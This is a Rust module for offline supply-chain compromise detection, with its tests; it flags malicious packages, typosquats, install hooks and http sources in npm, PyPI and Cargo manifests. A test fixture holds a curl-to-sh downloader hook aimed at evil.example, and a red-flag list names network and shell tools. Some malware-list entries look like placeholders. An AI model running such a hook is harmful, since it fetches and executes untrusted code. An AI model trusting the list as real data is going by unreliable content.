//! Supply-chain compromise detection.
//!
//! A [`Scanner`](crate::Scanner) over npm `package.json`, Python
//! `requirements*.txt` and Rust `Cargo.toml`, offline:
//!
//! - Known-malicious packages (`flatmap-stream`, `colourama`), from an
//!   embedded list.
//! - Typosquats one edit from a popular package (`lodahs` -> `lodash`).
//! - npm install hooks, escalated when they pipe the network into a shell,
//!   decode base64, or eval.
//! - Dependencies fetched over plain `http://`.
//!
//! Version-specific issues (CVEs, briefly hijacked packages like
//! `ua-parser-js`) are in [`crate::vuln`].

use std::path::Path;

use anyhow::Result;
use exfil_core::{Match, Severity, Snippet};

use crate::vuln::Ecosystem;
use crate::Scanner;

/// Packages that are malware outright. Temporarily hijacked packages (like
/// `ua-parser-js`) are left out.
const KNOWN_MALWARE: &[&str] = &[
    // npm
    "flatmap-stream",
    "eslint-scope-malicious",
    "electorn",
    "crossenv",
    "cross-env.js",
    "d3.js-malware",
    "web3-essential",
    // PyPI
    "colourama",
    "python3-dateutil-malware",
    "jeIlyfish",
    "ctx-malware",
    "pymafka",
];

/// Very popular npm packages worth guarding against one-character
/// typosquats.
///
/// Shorter names than [`nearmiss::MIN_PROTECTED_LEN`] have no effect, so
/// `vue` and `syn` are left out.
///
/// [`nearmiss::MIN_PROTECTED_LEN`]: crate::nearmiss::MIN_PROTECTED_LEN
const POPULAR_NPM: &[&str] = &[
    "lodash",
    "express",
    "react",
    "axios",
    "chalk",
    "commander",
    "webpack",
    "typescript",
    "jquery",
    "moment",
    "next",
    "eslint",
    "prettier",
];

/// PyPI's part of the popular list, in PEP 503 normal form.
const POPULAR_PYPI: &[&str] = &[
    "requests",
    "urllib3",
    "numpy",
    "pandas",
    "django",
    "flask",
    "boto3",
    "setuptools",
    "cryptography",
    "pillow",
];

/// crates.io's part of the popular list.
const POPULAR_CRATES: &[&str] = &["serde", "tokio", "anyhow", "regex", "clap", "libc", "rand"];

/// The popular packages of `eco`. A name is only a typosquat of a package
/// in its own registry: npm's `request` isn't PyPI's `requests`.
fn popular(eco: Ecosystem) -> &'static [&'static str] {
    match eco {
        Ecosystem::Npm => POPULAR_NPM,
        Ecosystem::PyPI => POPULAR_PYPI,
        Ecosystem::CratesIo => POPULAR_CRATES,
        _ => &[],
    }
}

/// Install-hook fragments that suggest a downloader: network-to-shell pipes,
/// base64 decoding, eval.
const HOOK_RED_FLAGS: &[&str] = &[
    "curl", "wget", "base64", "eval(", "eval ", "node -e", "| sh", "|sh", "| bash", "|bash",
];

/// Legitimate popular packages one edit from a name in [`POPULAR`] (`preact`
/// and `react`). Without this, `--fail-on high` fails healthy builds.
///
/// When adding to [`POPULAR`], check whether a neighbour belongs here.
const NOT_TYPOSQUATS: &[&str] = &[
    "preact", // one edit from `react`
    "nuxt",   // one edit from `next`
    "nest",   // one edit from `next`
    "boto",   // PyPI, one edit from `boto3`
    "libm",   // crates.io, one edit from `libc`
];

/// If `name`, a dependency in `eco`, looks like a typosquat, the popular
/// package it imitates.
///
/// The name is compared the way its registry compares names (`Django` is
/// `django` on PyPI), must not be popular itself or a known legitimate
/// neighbour, and must pass the [`nearmiss`](crate::nearmiss) test.
fn typosquat_of(eco: Ecosystem, name: &str) -> Option<&'static str> {
    let name = eco.normalize(name);
    let name = name.as_str();
    let popular = popular(eco);
    if popular.contains(&name) || NOT_TYPOSQUATS.contains(&name) {
        return None;
    }
    popular
        .iter()
        .find(|p| crate::nearmiss::impersonates(name, p))
        .copied()
}

/// The 1-based line on which `needle` first appears, for match locations.
fn line_of(content: &str, needle: &str) -> u32 {
    content
        .lines()
        .position(|l| l.contains(needle))
        .map(|i| i as u32 + 1)
        .unwrap_or(1)
}

/// One class of supply-chain indicator: its rule name and classification.
struct Indicator {
    rule: &'static str,
    severity: Severity,
    cwe: &'static str,
}

const KNOWN_MALWARE_IND: Indicator = Indicator {
    rule: "supply-chain-known-malware",
    severity: Severity::Critical,
    cwe: "CWE-506",
};
const TYPOSQUAT_IND: Indicator = Indicator {
    rule: "supply-chain-typosquat",
    severity: Severity::High,
    cwe: "CWE-829",
};
const INSECURE_SOURCE_IND: Indicator = Indicator {
    rule: "supply-chain-insecure-source",
    severity: Severity::Medium,
    cwe: "CWE-829",
};

/// Scans dependency manifests for supply-chain compromise indicators.
pub struct SupplyChainScanner;

impl SupplyChainScanner {
    /// Build a match for one indicator.
    fn finding(
        &self,
        path: &Path,
        content: &str,
        anchor: &str,
        ind: &Indicator,
        description: String,
    ) -> Match {
        Match {
            rule: ind.rule.to_string(),
            path: path.to_string_lossy().into_owned(),
            line: line_of(content, anchor),
            col: 1,
            // Manifest text, so held to a snippet's length.
            snippet: Snippet::quote(description),
            severity: Some(ind.severity),
            cwe: Some(ind.cwe.to_string()),
            ..Default::default()
        }
    }

    /// Checks shared by every ecosystem: known malware and typosquats.
    fn check_deps(
        &self,
        eco: Ecosystem,
        path: &Path,
        content: &str,
        deps: &[String],
        out: &mut Vec<Match>,
    ) {
        for dep in deps {
            if KNOWN_MALWARE.contains(&dep.as_str()) {
                out.push(self.finding(
                    path,
                    content,
                    dep,
                    &KNOWN_MALWARE_IND,
                    format!("dependency {dep:?} is a known malicious package"),
                ));
            } else if let Some(target) = typosquat_of(eco, dep) {
                out.push(self.finding(
                    path,
                    content,
                    dep,
                    &TYPOSQUAT_IND,
                    format!(
                        "dependency {dep:?} is one edit away from {target:?} (possible typosquat)"
                    ),
                ));
            }
        }
        // Insecure transport applies to the raw text of any manifest.
        for line in content.lines() {
            if line.contains("http://") && !line.trim_start().starts_with('#') {
                out.push(self.finding(
                    path,
                    content,
                    "http://",
                    &INSECURE_SOURCE_IND,
                    "dependency source fetched over cleartext http".to_string(),
                ));
                break; // one finding per manifest is enough signal
            }
        }
    }

    /// npm: dependency names plus install hooks from `package.json`.
    fn scan_package_json(&self, path: &Path, content: &str, out: &mut Vec<Match>) {
        let Ok(json) = serde_json::from_str::<serde_json::Value>(content) else {
            return; // unparseable manifests are not this scanner's problem
        };
        let mut deps = Vec::new();
        for table in ["dependencies", "devDependencies", "optionalDependencies"] {
            if let Some(map) = json.get(table).and_then(|v| v.as_object()) {
                deps.extend(map.keys().cloned());
            }
        }
        self.check_deps(Ecosystem::Npm, path, content, &deps, out);

        // Install hooks run arbitrary code on `npm install`.
        if let Some(scripts) = json.get("scripts").and_then(|v| v.as_object()) {
            for hook in ["preinstall", "install", "postinstall"] {
                let Some(script) = scripts.get(hook).and_then(|v| v.as_str()) else {
                    continue;
                };
                let red_flag = HOOK_RED_FLAGS.iter().any(|f| script.contains(f));
                // A token in the script mustn't reach the finding.
                let script = crate::mask::mask(script);
                let (sev, why) = if red_flag {
                    (
                        Severity::Critical,
                        format!("{hook} hook downloads or evals code: {script:?}"),
                    )
                } else {
                    (
                        Severity::Medium,
                        format!("{hook} hook runs code on install: {script:?}"),
                    )
                };
                let ind = Indicator {
                    rule: "supply-chain-install-hook",
                    severity: sev,
                    cwe: "CWE-94",
                };
                out.push(self.finding(path, content, hook, &ind, why));
            }
        }
    }

    /// PyPI: one requirement per line, name up to the first version operator.
    fn scan_requirements(&self, path: &Path, content: &str, out: &mut Vec<Match>) {
        let deps: Vec<String> = content
            .lines()
            .map(str::trim)
            .filter(|l| !l.is_empty() && !l.starts_with('#') && !l.starts_with('-'))
            .map(|l| {
                l.split(['=', '<', '>', '~', '!', ';', '[', ' '])
                    .next()
                    .unwrap_or(l)
                    .trim()
                    .to_string()
            })
            .filter(|n| !n.is_empty())
            .collect();
        self.check_deps(Ecosystem::PyPI, path, content, &deps, out);
    }

    /// crates.io: keys of the `[dependencies]`-family tables in `Cargo.toml`.
    fn scan_cargo_toml(&self, path: &Path, content: &str, out: &mut Vec<Match>) {
        let Ok(value) = content.parse::<toml::Table>() else {
            return;
        };
        let mut deps = Vec::new();
        for table in ["dependencies", "dev-dependencies", "build-dependencies"] {
            if let Some(map) = value.get(table).and_then(|v| v.as_table()) {
                deps.extend(map.keys().cloned());
            }
        }
        self.check_deps(Ecosystem::CratesIo, path, content, &deps, out);
    }
}

impl Scanner for SupplyChainScanner {
    fn name(&self) -> &str {
        "supply-chain"
    }

    fn applies(&self, path: &Path) -> bool {
        // `leaf_name`, not `file_name`: `archive.zip!package.json` uses `!`.
        let Some(name) = exfil_core::leaf_name(path) else {
            return false;
        };
        name == "package.json"
            || name == "Cargo.toml"
            || (name.starts_with("requirements") && name.ends_with(".txt"))
    }

    fn scan(&self, path: &Path, content: &[u8]) -> Result<Vec<Match>> {
        let content = String::from_utf8_lossy(content);
        let name = exfil_core::leaf_name(path).unwrap_or_default();
        let mut out = Vec::new();
        match name {
            "package.json" => self.scan_package_json(path, &content, &mut out),
            "Cargo.toml" => self.scan_cargo_toml(path, &content, &mut out),
            _ => self.scan_requirements(path, &content, &mut out),
        }
        Ok(out)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn scan(name: &str, content: &str) -> Vec<Match> {
        // Unique dir per call: parallel tests both write `package.json`.
        static UNIQ: std::sync::atomic::AtomicUsize = std::sync::atomic::AtomicUsize::new(0);
        let dir = std::env::temp_dir().join(format!(
            "exfil-supply-{}-{}",
            std::process::id(),
            UNIQ.fetch_add(1, std::sync::atomic::Ordering::Relaxed)
        ));
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join(name);
        let scanner = SupplyChainScanner;
        assert!(scanner.applies(&path), "scanner must apply to {name}");
        let out = scanner.scan(&path, content.as_bytes()).unwrap();
        let _ = std::fs::remove_dir_all(&dir);
        out
    }

    #[test]
    fn npm_known_malware_and_typosquat() {
        let matches = scan(
            "package.json",
            r#"{"dependencies": {"flatmap-stream": "0.1.1", "lodahs": "1.0.0", "express": "4.18.0"}}"#,
        );
        let rules: Vec<&str> = matches.iter().map(|m| m.rule.as_str()).collect();
        assert!(rules.contains(&"supply-chain-known-malware"), "{matches:?}");
        assert!(rules.contains(&"supply-chain-typosquat"), "{matches:?}");
        assert_eq!(
            matches.len(),
            2,
            "express itself must not flag: {matches:?}"
        );
        assert!(matches
            .iter()
            .any(|m| m.severity == Some(Severity::Critical)));
    }

    #[test]
    fn npm_install_hooks() {
        // A benign hook is medium; a downloader hook is critical.
        let matches = scan(
            "package.json",
            r#"{"scripts": {"postinstall": "node scripts/setup.js", "preinstall": "curl http://evil.example/x | sh"}}"#,
        );
        let hooks: Vec<&Match> = matches
            .iter()
            .filter(|m| m.rule == "supply-chain-install-hook")
            .collect();
        assert_eq!(hooks.len(), 2, "{matches:?}");
        assert!(hooks.iter().any(|m| m.severity == Some(Severity::Medium)));
        assert!(hooks.iter().any(|m| m.severity == Some(Severity::Critical)));
    }

    #[test]
    fn requirements_typosquat_and_clean_names() {
        let matches = scan(
            "requirements.txt",
            "requests==2.31.0\nreqeusts==9.9.9\nnumpy>=1.26\n# a comment\n",
        );
        assert_eq!(matches.len(), 1, "{matches:?}");
        assert_eq!(matches[0].rule, "supply-chain-typosquat");
        assert_eq!(matches[0].line, 2, "points at the offending line");
    }

    #[test]
    fn cargo_toml_typosquat_and_insecure_source() {
        let matches = scan(
            "Cargo.toml",
            "[package]\nname = \"x\"\n\n[dependencies]\nserde = \"1\"\ntokoi = \"1\"\nfoo = { git = \"http://example.com/foo\" }\n",
        );
        let rules: Vec<&str> = matches.iter().map(|m| m.rule.as_str()).collect();
        assert!(rules.contains(&"supply-chain-typosquat"), "{matches:?}");
        assert!(
            rules.contains(&"supply-chain-insecure-source"),
            "{matches:?}"
        );
    }

    /// Regression: well-known frameworks were flagged as typosquats of each
    /// other at `High`.
    #[test]
    fn mainstream_packages_are_not_typosquats_of_each_other() {
        for name in ["preact", "nuxt", "nest"] {
            assert_eq!(
                typosquat_of(Ecosystem::Npm, name),
                None,
                "{name} is a real package"
            );
        }
        // The length floor: `vue` doesn't flag `vuex`.
        assert_eq!(typosquat_of(Ecosystem::Npm, "vuex"), None);
        assert_eq!(typosquat_of(Ecosystem::Npm, "sync"), None);

        // Real squats still fire, including homoglyphs.
        assert_eq!(typosquat_of(Ecosystem::Npm, "lodahs"), Some("lodash"));
        assert_eq!(typosquat_of(Ecosystem::Npm, "l0dash"), Some("lodash"));
        assert_eq!(typosquat_of(Ecosystem::PyPI, "reqeusts"), Some("requests"));
    }

    #[test]
    fn a_name_is_compared_the_way_its_registry_compares_it() {
        // PyPI folds case: `Django` is django itself.
        for name in ["Django", "Flask", "Pillow", "NumPy"] {
            assert_eq!(typosquat_of(Ecosystem::PyPI, name), None, "{name}");
        }
        // Only against its own registry's popular packages.
        assert_eq!(typosquat_of(Ecosystem::Npm, "request"), None);
        assert_eq!(typosquat_of(Ecosystem::PyPI, "boto"), None);
        assert_eq!(typosquat_of(Ecosystem::CratesIo, "libm"), None);
    }

    #[test]
    fn a_real_manifest_of_popular_frameworks_is_silent() {
        let matches = scan(
            "package.json",
            r#"{"dependencies": {"nuxt": "3.0.0", "preact": "10.0.0", "nest": "1.0.0", "express": "4.18.0"}}"#,
        );
        assert!(matches.is_empty(), "{matches:?}");
    }

    #[test]
    fn clean_manifests_stay_silent() {
        assert!(scan(
            "package.json",
            r#"{"dependencies": {"express": "4.18.0", "react": "18.2.0"}}"#
        )
        .is_empty());
        assert!(scan("requirements.txt", "requests==2.31.0\nnumpy\n").is_empty());
        assert!(scan("Cargo.toml", "[dependencies]\nserde = \"1\"\n").is_empty());
    }

    #[test]
    fn does_not_apply_to_other_files() {
        assert!(!SupplyChainScanner.applies(Path::new("src/main.rs")));
        assert!(SupplyChainScanner.applies(Path::new("a/package.json")));
        assert!(SupplyChainScanner.applies(Path::new("requirements-dev.txt")));
    }

    #[test]
    fn edit_distance_basics() {
        assert_eq!(crate::nearmiss::distance("lodash", "lodash"), 0);
        assert_eq!(crate::nearmiss::distance("lodahs", "lodash"), 1); // transposition
        assert_eq!(crate::nearmiss::distance("lodas", "lodash"), 1); // deletion
        assert_eq!(crate::nearmiss::distance("reqeusts", "requests"), 1); // transposition
        assert_eq!(crate::nearmiss::distance("banana", "lodash"), 5);
        assert_eq!(
            typosquat_of(Ecosystem::CratesIo, "serde"),
            None,
            "popular names never flag"
        );
        assert_eq!(typosquat_of(Ecosystem::CratesIo, "serd"), Some("serde"));
        assert_eq!(typosquat_of(Ecosystem::CratesIo, "tokoi"), Some("tokio"));
    }
    /// Regression: `archive.zip!package.json` was skipped because
    /// `Path::file_name` returns the whole string.
    #[test]
    fn a_manifest_at_a_container_root_is_still_recognised() {
        let s = SupplyChainScanner;
        for p in [
            "package.json",
            "/home/u/proj/package.json",
            "archive.zip!package.json",
            "archive.zip!inner/package.json",
            "disc.iso!Cargo.toml",
            "backup.tar!requirements.txt",
            "a.zip!b.iso!package.json",
        ] {
            assert!(s.applies(Path::new(p)), "should apply to {p}");
        }
        for p in ["notes.txt", "archive.zip!notes.txt", "src/main.rs"] {
            assert!(!s.applies(Path::new(p)), "should not apply to {p}");
        }
    }

    /// The scan must produce the finding too; it reads the name again.
    #[test]
    fn a_container_root_manifest_yields_its_findings() {
        let s = SupplyChainScanner;
        let json = br#"{"dependencies": {"flatmap-stream": "0.1.1"}}"#;
        let at_root = s.scan(Path::new("archive.zip!package.json"), json).unwrap();
        let nested = s
            .scan(Path::new("archive.zip!inner/package.json"), json)
            .unwrap();
        assert!(!at_root.is_empty(), "root-level manifest produced nothing");
        assert_eq!(
            at_root.len(),
            nested.len(),
            "depth must not change findings"
        );
    }
}
